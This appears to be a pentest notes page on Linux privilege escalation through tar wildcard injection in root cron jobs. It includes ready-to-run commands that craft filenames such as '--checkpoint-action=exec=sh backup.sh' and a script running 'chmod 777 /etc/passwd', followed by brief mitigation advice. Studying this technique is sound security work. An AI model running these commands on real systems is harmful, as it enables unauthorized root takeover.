# Cron (Wildcards) - Wildcard Injection (* Expansion)

Wildcard Injection (Wildcard Expansion Exploit) happens when a privileged cron job runs a command with a wildcard (`*`), allowing an attacker who can write files in the targeted directory to create malicious filenames that get interpreted as options or commands during wildcard expansion. This can lead to serious privilege escalation or code execution.

## Example Cron Jobs Vulnerable to Wildcard Injection

```bash
cat /etc/crontab
```

```bash
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin:/home/armour

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
  *  *  *  *  * root backup.sh
  *  *  *  *  * root run.sh
  *  *  *  *  * root /opt/my_script.sh
  *  *  *  *  * root /opt/my_backup.sh
  0  0  1  1  * root /opt/new_year.sh
  *  *  *  *  * root /usr/bin/bash /script/*.sh
  *  *  *  *  * root /usr/bin/tar czf /backup/armour/`date "+\%F-\%H-\%M"`.tar.gz /home/armour/*
```

## How the Exploit Works

- You, as a non-privileged user, create malicious filenames in `/home/armour/` that tar will expand:

```bash
cd /home/armour/
```

```bash
echo 'chmod 777 /etc/passwd' > backup.sh
```

```bash
chmod +x backup.sh
```

```bash
echo "" > "--checkpoint-action=exec=sh backup.sh"
```

```bash
echo "" > --checkpoint=1
```

- These filenames look like tar options (`--checkpoint-action=exec=sh backup.sh`).

- When tar runs with the wildcard, it treats these filenames as command options.

- The `--checkpoint-action=exec=sh backup.sh` option causes tar to execute the malicious `backup.sh`.

### Demonstration with Script `/opt/my_backup.sh`

```bash
#!/bin/sh
cd /home/armour/
tar czf /backup/armour/1.tar.gz *
```

- This script runs as root through cron:

```bash
* * * * * root /opt/my_backup.sh
```

- Since the script uses the wildcard `*`, any maliciously named file in `/home/armour/` is interpreted as tar options.

## Additional Exploit Techniques

- Using wildcards in cron to run any `.sh` files:

```bash
* * * * * root /usr/bin/bash /script/*.sh
```

- If `/script/` is writable, attacker places malicious scripts to be executed with root privileges.


```bash
echo 'chmod 777 /etc/passwd' > /script/backup.sh
```

## Summary and Mitigation

- Wildcard expansion in privileged cron jobs is dangerous if target directories are writable by non-privileged users.

- Attackers exploit file names starting with `--` or special tar options to run arbitrary commands.

- Always restrict script directory permissions to root only.

- Avoid wildcards in scripts run with elevated privileges or sanitize input filenames.

- Monitor cron jobs and script permissions regularly to prevent abuse.

## Related
- [Cron (File Overwrite)](Cron-(File-Overwrite).md) — sibling writable-script cron abuse
- [Cron (Path)](Cron-(Path).md) — sibling cron PATH-hijack
- [pspy unprivileged Linux process snooping](../pspy-unprivileged-Linux-process-snooping.md) — spot tar wildcard cron jobs
- [Cron logs](Cron-logs.md) — find scheduled jobs in logs
- [Linux Privilege Escalation](../README.md) — parent privesc overview
